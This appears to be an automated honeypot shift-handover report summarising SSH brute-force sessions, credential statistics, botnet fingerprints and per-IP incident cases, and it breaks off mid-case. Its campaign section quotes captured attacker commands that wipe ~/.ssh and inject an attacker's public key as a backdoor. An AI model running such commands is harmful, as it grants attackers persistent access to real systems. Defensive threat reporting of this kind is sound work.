# 🛡 THIR · SOC Shift Handover Report

| Field | Value |
|---|---|
| **Report Date** | 2026-12-16 |
| **Generated At** | 2026-12-16T05:28:31Z |
| **Shift Time** | 05:28 UTC |
| **Honeypot Status** | ✅ HEALTHY |
| **Source** | Cowrie SSH Honeypot · Oracle Cloud HA · Port 2222 |

---

## 📊 Executive Summary

| Metric | Value |
|---|---|
| Total Sessions Captured | **137** |
| Confirmed Threats | **129** |
| False Positives Filtered | **8** (5.8%) |
| Unique Attacker IPs | **55** |
| Countries of Origin | **17** |
| High Severity Cases | **84** |
| Medium Severity Cases | **1** |
| Low Severity Cases | **52** |
| Malware Samples Analyzed | **107** HIGH · **293** MED · 414 empty upload attempt(s) |

---

## 🔑 Credential Intelligence

| Metric | Value |
|---|---|
| Total Auth Attempts | **1889** |
| Unique Credential Pairs | **1241** |
| Unique Usernames | **420** |
| Unique Passwords | **842** |
| Successful Auth Pairs | **1876** |

**Top Usernames:**

| Username | Attempts |
|---|---|
| `root` | 724 |
| `ubuntu` | 54 |
| `admin` | 53 |
| `user` | 39 |
| `deploy` | 29 |

**Top Passwords:**

| Password | Attempts |
|---|---|
| `123456` | 91 |
| `123` | 55 |
| `1234` | 42 |
| `12345678` | 30 |
| `1` | 26 |

**Top Credential Pairs:**

| Username | Password | Attempts |
|---|---|---|
| `pi` | `abcd1234` | 8 |
| `root` | `admin123` | 5 |
| `root` | `root123` | 4 |
| `root` | `admin` | 4 |
| `root` | `111111` | 4 |

**⚠️ Successful Auth Pairs (Priority — cross-reference with IR cases):**

| Username | Password | Source IP | Timestamp |
|---|---|---|---|
| `root` | `QWEqwe123` | `77.239.124.215` | 2026-12-16T01:44:21 |
| `trader` | `1234` | `77.239.124.216` | 2026-12-16T01:44:24 |
| `root` | `Nilesh0210!!xa` | `77.239.124.215` | 2026-12-16T01:44:26 |
| `ubuntu` | `Ab123456` | `77.239.124.216` | 2026-12-16T01:44:30 |
| `root` | `************` | `77.239.124.215` | 2026-12-16T01:44:31 |
| `david` | `david` | `77.239.124.215` | 2026-12-16T01:44:36 |
| `node` | `123456` | `77.239.124.216` | 2026-12-16T01:44:36 |
| `calvin` | `calvin` | `77.239.124.216` | 2026-12-16T01:44:41 |
| `root` | `dxfUgwfiNcx8` | `77.239.124.215` | 2026-12-16T01:44:41 |
| `runner` | `123456` | `77.239.124.215` | 2026-12-16T01:44:46 |
| `operator` | `operator2026` | `77.239.124.216` | 2026-12-16T01:44:47 |
| `root` | `1411` | `77.239.124.215` | 2026-12-16T01:44:51 |
| `root` | `BsCs@!2023Lhr` | `77.239.124.216` | 2026-12-16T01:44:53 |
| `gitlab-runner` | `test` | `77.239.124.215` | 2026-12-16T01:44:56 |
| `ftpuser` | `12345678` | `77.239.124.216` | 2026-12-16T01:44:59 |
| `root` | `aassddff` | `77.239.124.215` | 2026-12-16T01:45:02 |
| `john` | `john` | `77.239.124.216` | 2026-12-16T01:45:03 |
| `test` | `test` | `77.239.124.215` | 2026-12-16T01:45:07 |
| `root` | `Pass@123` | `77.239.124.216` | 2026-12-16T01:45:09 |
| `root` | `linux123456789` | `77.239.124.215` | 2026-12-16T01:45:12 |
_… 1856 more successful pair(s) in credentials.json_

---

## 🖥 SSH Fingerprint Intelligence

| Metric | Value |
|---|---|
| Total Sessions Parsed | **137** |
| Sessions with Fingerprint | **16** |
| Unique HASSH Fingerprints | **16** |

**Client Family Distribution:**

| Client Family | Sessions |
|---|---|
| Go SSH scanner | 80 |
| libssh | 5 |
| Unknown | 4 |
| Paramiko (Python) | 1 |
| OpenSSH | 1 |

**⚠️ Botnet/Scanner KEX Signatures Detected:**

| HASSH | Signature | Sessions | IPs |
|---|---|---|---|
| `2ec37a7cc8da...` | Mirai/variant | 63 | 2 |
| `0a07365cc01f...` | Generic scanner | 8 | 4 |
| `52c99fce46b6...` | Mirai/variant | 2 | 2 |
| `084386fa7ae5...` | Mirai/variant | 2 | 2 |
| `f555226df196...` | Mirai/variant | 2 | 2 |

**Top Fingerprints:**

| HASSH | Client | Sessions | IPs | Botnet Sig |
|---|---|---|---|---|
| `2ec37a7cc8da...` | Go SSH scanner | 63 | 2 | Mirai/variant |
| `0a07365cc01f...` | Go SSH scanner | 8 | 4 | Generic scanner |
| `95420f9d932d...` | Unknown | 2 | 2 | — |
| `52c99fce46b6...` | Go SSH scanner | 2 | 2 | Mirai/variant |
| `084386fa7ae5...` | Go SSH scanner | 2 | 2 | Mirai/variant |
| `f555226df196...` | libssh | 2 | 2 | Mirai/variant |
| `03a80b21afa8...` | libssh | 2 | 1 | Modern SSH client |
| `39810c8bc443...` | Go SSH scanner | 2 | 2 | Mirai/variant |

---

## ⚔️ Attack Campaign Intelligence

| Metric | Value |
|---|---|
| Total Command Clusters | **71** |
| Campaign Clusters | **2** |
| Highest Severity | **HIGH** |

**Active Campaigns:**

| Campaign | Severity | Sessions | IPs | TTPs |
|---|---|---|---|---|
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 2 | 2 | `T1021.004, T1078, T1082, T1592` |
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 1 | 1 | `T1021.004, T1078, T1070, T1140` |

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
```
cat /proc/loadavg
```
```
uptime
```
```
cat /proc/uptime
```
Source IPs: `69.181.53.193`, `103.44.14.24`

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
Source IPs: `103.248.120.6`

---

## 🌐 ASN Cluster Intelligence

| Metric | Value |
|---|---|
| Total IPs Analysed | **55** |
| Unique ASNs | **29** |
| High-Risk ASNs | **26** |
| Anon Infrastructure ASNs | **0** |

**Top Attack ASNs:**

| ASN | Provider | IPs | Risk |
|---|---|---|---|
| `AS0` |  | 11 | HIGH |
| `AS398324` | Censys, Inc. | 6 | HIGH |
| `AS15169` | Google LLC | 5 | HIGH |
| `AS198364` | BANATSYNC SRL | 3 | HIGH |
| `AS63949` | Akamai Connected Cloud | 3 | HIGH |
| `AS8075` | Microsoft Corporation | 2 | HIGH |
| `AS6939` | Hurricane Electric LLC | 2 | HIGH |
| `AS25369` | Hydra Communications Ltd | 2 | HIGH |

---

---

## 🚨 Priority Cases — Immediate Attention (85)

> Cases with auth success, command execution, or file downloads.
> Each requires individual review. Never grouped.

### 🔴 HIGH · IR-0b316752a157

| Field | Detail |
|---|---|
| **Source IP** | `77.239.124[.]215` |
| **First Seen** | 2026-12-16 01:44 |
| **Last Seen** | 2026-12-16 01:44 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 01:44:20` | `cowrie.session.connect` |
| `2026-12-16 01:44:20` | `cowrie.client.version` |
| `2026-12-16 01:44:20` | `cowrie.client.kex` |
| `2026-12-16 01:44:21` | `cowrie.login.success` |
| `2026-12-16 01:44:22` | `cowrie.session.params` |
| `2026-12-16 01:44:22` | `cowrie.command.input` |
| `2026-12-16 01:44:22` | `cowrie.log.closed` |
| `2026-12-16 01:44:22` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.239.124[.]215` to AbuseIPDB if not already reported
- [ ] Block `77.239.124[.]215` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-42988f2fa682

| Field | Detail |
|---|---|
| **Source IP** | `77.239.124[.]216` |
| **First Seen** | 2026-12-16 01:44 |
| **Last Seen** | 2026-12-16 01:44 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 01:44:24` | `cowrie.session.connect` |
| `2026-12-16 01:44:24` | `cowrie.client.version` |
| `2026-12-16 01:44:24` | `cowrie.client.kex` |
| `2026-12-16 01:44:24` | `cowrie.login.success` |
| `2026-12-16 01:44:26` | `cowrie.session.params` |
| `2026-12-16 01:44:26` | `cowrie.command.input` |
| `2026-12-16 01:44:26` | `cowrie.log.closed` |
| `2026-12-16 01:44:26` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.239.124[.]216` to AbuseIPDB if not already reported
- [ ] Block `77.239.124[.]216` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-ce8bfd293a29

| Field | Detail |
|---|---|
| **Source IP** | `77.239.124[.]215` |
| **First Seen** | 2026-12-16 02:00 |
| **Last Seen** | 2026-12-16 02:00 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 02:00:03` | `cowrie.session.connect` |
| `2026-12-16 02:00:04` | `cowrie.client.version` |
| `2026-12-16 02:00:04` | `cowrie.client.kex` |
| `2026-12-16 02:00:05` | `cowrie.login.success` |
| `2026-12-16 02:00:06` | `cowrie.session.params` |
| `2026-12-16 02:00:06` | `cowrie.command.input` |
| `2026-12-16 02:00:07` | `cowrie.log.closed` |
| `2026-12-16 02:00:07` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.239.124[.]215` to AbuseIPDB if not already reported
- [ ] Block `77.239.124[.]215` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-606c211d194a

| Field | Detail |
|---|---|
| **Source IP** | `77.239.124[.]216` |
| **First Seen** | 2026-12-16 02:00 |
| **Last Seen** | 2026-12-16 02:00 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 02:00:04` | `cowrie.session.connect` |
| `2026-12-16 02:00:04` | `cowrie.client.version` |
| `2026-12-16 02:00:04` | `cowrie.client.kex` |
| `2026-12-16 02:00:05` | `cowrie.login.success` |
| `2026-12-16 02:00:07` | `cowrie.session.params` |
| `2026-12-16 02:00:07` | `cowrie.command.input` |
| `2026-12-16 02:00:07` | `cowrie.log.closed` |
| `2026-12-16 02:00:07` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.239.124[.]216` to AbuseIPDB if not already reported
- [ ] Block `77.239.124[.]216` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-1f179abd44ca

| Field | Detail |
|---|---|
| **Source IP** | `35.206.147[.]122` |
| **First Seen** | 2026-12-16 02:19 |
| **Last Seen** | 2026-12-16 02:19 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `Accept: application/json, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 02:19:52` | `cowrie.session.connect` |
| `2026-12-16 02:19:52` | `cowrie.login.success` |
| `2026-12-16 02:19:53` | `cowrie.session.params` |
| `2026-12-16 02:19:53` | `cowrie.command.input` |
| `2026-12-16 02:19:53` | `cowrie.command.failed` |
| `2026-12-16 02:19:53` | `cowrie.command.input` |
| `2026-12-16 02:19:53` | `cowrie.command.failed` |
| `2026-12-16 02:19:53` | `cowrie.command.input` |
| `2026-12-16 02:19:53` | `cowrie.log.closed` |
| `2026-12-16 02:19:53` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.206.147[.]122` to AbuseIPDB if not already reported
- [ ] Block `35.206.147[.]122` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-696049f034ed

| Field | Detail |
|---|---|
| **Source IP** | `35.206.147[.]122` |
| **First Seen** | 2026-12-16 02:19 |
| **Last Seen** | 2026-12-16 02:19 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `HL:19` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 02:19:53` | `cowrie.session.connect` |
| `2026-12-16 02:19:53` | `cowrie.login.success` |
| `2026-12-16 02:19:54` | `cowrie.session.params` |
| `2026-12-16 02:19:54` | `cowrie.command.input` |
| `2026-12-16 02:19:54` | `cowrie.command.failed` |
| `2026-12-16 02:19:54` | `cowrie.command.input` |
| `2026-12-16 02:19:54` | `cowrie.log.closed` |
| `2026-12-16 02:19:54` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.206.147[.]122` to AbuseIPDB if not already reported
- [ ] Block `35.206.147[.]122` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9a8c7dcb356f

| Field | Detail |
|---|---|
| **Source IP** | `35.206.147[.]122` |
| **First Seen** | 2026-12-16 02:19 |
| **Last Seen** | 2026-12-16 02:19 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: nerva/1.0, Accept-Encoding: gzip` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 02:19:54` | `cowrie.session.connect` |
| `2026-12-16 02:19:54` | `cowrie.login.success` |
| `2026-12-16 02:19:54` | `cowrie.session.params` |
| `2026-12-16 02:19:54` | `cowrie.command.input` |
| `2026-12-16 02:19:54` | `cowrie.command.failed` |
| `2026-12-16 02:19:54` | `cowrie.command.input` |
| `2026-12-16 02:19:54` | `cowrie.command.failed` |
| `2026-12-16 02:19:54` | `cowrie.command.input` |
| `2026-12-16 02:19:54` | `cowrie.log.closed` |
| `2026-12-16 02:19:54` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.206.147[.]122` to AbuseIPDB if not already reported
- [ ] Block `35.206.147[.]122` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-26cca5a48406

| Field | Detail |
|---|---|
| **Source IP** | `35.206.147[.]122` |
| **First Seen** | 2026-12-16 02:19 |
| **Last Seen** | 2026-12-16 02:20 |
| **Session Duration** | 5s |
| **Login Attempts** | 2 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 02:19:55` | `cowrie.session.connect` |
| `2026-12-16 02:19:55` | `cowrie.login.success` |
| `2026-12-16 02:19:55` | `cowrie.login.success` |
| `2026-12-16 02:19:55` | `cowrie.session.params` |
| `2026-12-16 02:20:00` | `cowrie.log.closed` |
| `2026-12-16 02:20:00` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.206.147[.]122` to AbuseIPDB if not already reported
- [ ] Block `35.206.147[.]122` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e8309f82f16c

| Field | Detail |
|---|---|
| **Source IP** | `35.206.147[.]122` |
| **First Seen** | 2026-12-16 02:20 |
| **Last Seen** | 2026-12-16 02:20 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: nerva/1.0, Content-Length: 399, Content-Type: text/xml; charset=utf-8, Soapaction: , Accept-Encoding: gzip` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 02:20:00` | `cowrie.session.connect` |
| `2026-12-16 02:20:00` | `cowrie.login.success` |
| `2026-12-16 02:20:00` | `cowrie.session.params` |
| `2026-12-16 02:20:00` | `cowrie.command.input` |
| `2026-12-16 02:20:00` | `cowrie.command.failed` |
| `2026-12-16 02:20:00` | `cowrie.command.input` |
| `2026-12-16 02:20:00` | `cowrie.command.failed` |
| `2026-12-16 02:20:00` | `cowrie.command.input` |
| `2026-12-16 02:20:00` | `cowrie.command.failed` |
| `2026-12-16 02:20:00` | `cowrie.command.input` |
| `2026-12-16 02:20:00` | `cowrie.command.failed` |
| `2026-12-16 02:20:00` | `cowrie.command.input` |
| `2026-12-16 02:20:00` | `cowrie.command.failed` |
| `2026-12-16 02:20:00` | `cowrie.command.input` |
| `2026-12-16 02:20:00` | `cowrie.command.input` |
| … | _12 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `35.206.147[.]122` to AbuseIPDB if not already reported
- [ ] Block `35.206.147[.]122` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-978b3e72656f

| Field | Detail |
|---|---|
| **Source IP** | `35.210.108[.]150` |
| **First Seen** | 2026-12-16 02:32 |
| **Last Seen** | 2026-12-16 02:32 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `Accept: application/json, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 02:32:28` | `cowrie.session.connect` |
| `2026-12-16 02:32:28` | `cowrie.login.success` |
| `2026-12-16 02:32:28` | `cowrie.session.params` |
| `2026-12-16 02:32:28` | `cowrie.command.input` |
| `2026-12-16 02:32:28` | `cowrie.command.failed` |
| `2026-12-16 02:32:28` | `cowrie.command.input` |
| `2026-12-16 02:32:28` | `cowrie.command.failed` |
| `2026-12-16 02:32:28` | `cowrie.command.input` |
| `2026-12-16 02:32:28` | `cowrie.log.closed` |
| `2026-12-16 02:32:28` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.108[.]150` to AbuseIPDB if not already reported
- [ ] Block `35.210.108[.]150` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-a643870cbdee

| Field | Detail |
|---|---|
| **Source IP** | `45.198.224[.]192` |
| **First Seen** | 2026-12-16 02:47 |
| **Last Seen** | 2026-12-16 02:47 |
| **Session Duration** | 5s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo QZ9$((3+4)), (3+4` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 02:47:49` | `cowrie.session.connect` |
| `2026-12-16 02:47:49` | `cowrie.login.success` |
| `2026-12-16 02:47:50` | `cowrie.session.params` |
| `2026-12-16 02:47:50` | `cowrie.command.input` |
| `2026-12-16 02:47:50` | `cowrie.command.input` |
| `2026-12-16 02:47:54` | `cowrie.log.closed` |
| `2026-12-16 02:47:54` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `45.198.224[.]192` to AbuseIPDB if not already reported
- [ ] Block `45.198.224[.]192` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-a4e3ac0a6799

| Field | Detail |
|---|---|
| **Source IP** | `80.94.92[.]179` |
| **First Seen** | 2026-12-16 02:52 |
| **Last Seen** | 2026-12-16 02:52 |
| **Session Duration** | 11s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_2f5d76a97de54e2bb5cfbe02b7247b8d_small_control'"'"' '"'"'check_2f5d76a97de54e2bb5cfbe02b7247b8d'"'"'', printf '\n%s|%s\n' 'check_2f5d76a97de54e2bb5cfbe02b7247b8d_small_control' 'check_2f5d76a97de54e2bb5cfbe02b7247b8d', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_2f5d76a97de54e2bb5cfbe02b7247b8d_small_math'"'"' "$((162*648+1))"', (162*648+1, printf '\n%s|%s\n' 'check_2f5d76a97de54e2bb5cfbe02b7247b8d_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 02:52:22` | `cowrie.session.connect` |
| `2026-12-16 02:52:23` | `cowrie.client.version` |
| `2026-12-16 02:52:23` | `cowrie.client.kex` |
| `2026-12-16 02:52:26` | `cowrie.login.success` |
| `2026-12-16 02:52:29` | `cowrie.client.size` |
| `2026-12-16 02:52:30` | `cowrie.session.params` |
| `2026-12-16 02:52:31` | `cowrie.command.input` |
| `2026-12-16 02:52:31` | `cowrie.command.input` |
| `2026-12-16 02:52:31` | `cowrie.command.input` |
| `2026-12-16 02:52:31` | `cowrie.command.input` |
| `2026-12-16 02:52:31` | `cowrie.command.input` |
| `2026-12-16 02:52:31` | `cowrie.command.input` |
| `2026-12-16 02:52:31` | `cowrie.command.input` |
| `2026-12-16 02:52:31` | `cowrie.command.input` |
| `2026-12-16 02:52:31` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `80.94.92[.]179` to AbuseIPDB if not already reported
- [ ] Block `80.94.92[.]179` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-cbd1246cde89

| Field | Detail |
|---|---|
| **Source IP** | `80.94.92[.]179` |
| **First Seen** | 2026-12-16 02:54 |
| **Last Seen** | 2026-12-16 02:54 |
| **Session Duration** | 12s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_ff95485923fd12c45ae2e390e6b0e5d1_small_control'"'"' '"'"'check_ff95485923fd12c45ae2e390e6b0e5d1'"'"'', printf '\n%s|%s\n' 'check_ff95485923fd12c45ae2e390e6b0e5d1_small_control' 'check_ff95485923fd12c45ae2e390e6b0e5d1', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_ff95485923fd12c45ae2e390e6b0e5d1_small_math'"'"' "$((625*684+52))"', (625*684+52, printf '\n%s|%s\n' 'check_ff95485923fd12c45ae2e390e6b0e5d1_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 02:54:47` | `cowrie.session.connect` |
| `2026-12-16 02:54:47` | `cowrie.client.version` |
| `2026-12-16 02:54:47` | `cowrie.client.kex` |
| `2026-12-16 02:54:51` | `cowrie.login.success` |
| `2026-12-16 02:54:53` | `cowrie.client.size` |
| `2026-12-16 02:54:54` | `cowrie.session.params` |
| `2026-12-16 02:54:55` | `cowrie.command.input` |
| `2026-12-16 02:54:55` | `cowrie.command.input` |
| `2026-12-16 02:54:55` | `cowrie.command.input` |
| `2026-12-16 02:54:55` | `cowrie.command.input` |
| `2026-12-16 02:54:55` | `cowrie.command.input` |
| `2026-12-16 02:54:55` | `cowrie.command.input` |
| `2026-12-16 02:54:55` | `cowrie.command.input` |
| `2026-12-16 02:54:55` | `cowrie.command.input` |
| `2026-12-16 02:54:55` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `80.94.92[.]179` to AbuseIPDB if not already reported
- [ ] Block `80.94.92[.]179` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-d3a1fee7b60d

| Field | Detail |
|---|---|
| **Source IP** | `35.210.223[.]127` |
| **First Seen** | 2026-12-16 02:56 |
| **Last Seen** | 2026-12-16 02:56 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `Accept: application/json, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 02:56:51` | `cowrie.session.connect` |
| `2026-12-16 02:56:51` | `cowrie.login.success` |
| `2026-12-16 02:56:52` | `cowrie.session.params` |
| `2026-12-16 02:56:52` | `cowrie.command.input` |
| `2026-12-16 02:56:52` | `cowrie.command.failed` |
| `2026-12-16 02:56:52` | `cowrie.command.input` |
| `2026-12-16 02:56:52` | `cowrie.command.failed` |
| `2026-12-16 02:56:52` | `cowrie.command.input` |
| `2026-12-16 02:56:52` | `cowrie.log.closed` |
| `2026-12-16 02:56:52` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.223[.]127` to AbuseIPDB if not already reported
- [ ] Block `35.210.223[.]127` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-4a9841e8fca8

| Field | Detail |
|---|---|
| **Source IP** | `80.94.92[.]179` |
| **First Seen** | 2026-12-16 02:57 |
| **Last Seen** | 2026-12-16 02:57 |
| **Session Duration** | 11s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_2d04a6f80413f32c35f65d119d420040_small_control'"'"' '"'"'check_2d04a6f80413f32c35f65d119d420040'"'"'', printf '\n%s|%s\n' 'check_2d04a6f80413f32c35f65d119d420040_small_control' 'check_2d04a6f80413f32c35f65d119d420040', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_2d04a6f80413f32c35f65d119d420040_small_math'"'"' "$((558*132+79))"', (558*132+79, printf '\n%s|%s\n' 'check_2d04a6f80413f32c35f65d119d420040_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 02:57:10` | `cowrie.session.connect` |
| `2026-12-16 02:57:11` | `cowrie.client.version` |
| `2026-12-16 02:57:11` | `cowrie.client.kex` |
| `2026-12-16 02:57:14` | `cowrie.login.success` |
| `2026-12-16 02:57:17` | `cowrie.client.size` |
| `2026-12-16 02:57:18` | `cowrie.session.params` |
| `2026-12-16 02:57:19` | `cowrie.command.input` |
| `2026-12-16 02:57:19` | `cowrie.command.input` |
| `2026-12-16 02:57:19` | `cowrie.command.input` |
| `2026-12-16 02:57:19` | `cowrie.command.input` |
| `2026-12-16 02:57:19` | `cowrie.command.input` |
| `2026-12-16 02:57:19` | `cowrie.command.input` |
| `2026-12-16 02:57:19` | `cowrie.command.input` |
| `2026-12-16 02:57:19` | `cowrie.command.input` |
| `2026-12-16 02:57:19` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `80.94.92[.]179` to AbuseIPDB if not already reported
- [ ] Block `80.94.92[.]179` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-c06d39492560

| Field | Detail |
|---|---|
| **Source IP** | `80.94.92[.]179` |
| **First Seen** | 2026-12-16 02:59 |
| **Last Seen** | 2026-12-16 02:59 |
| **Session Duration** | 11s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
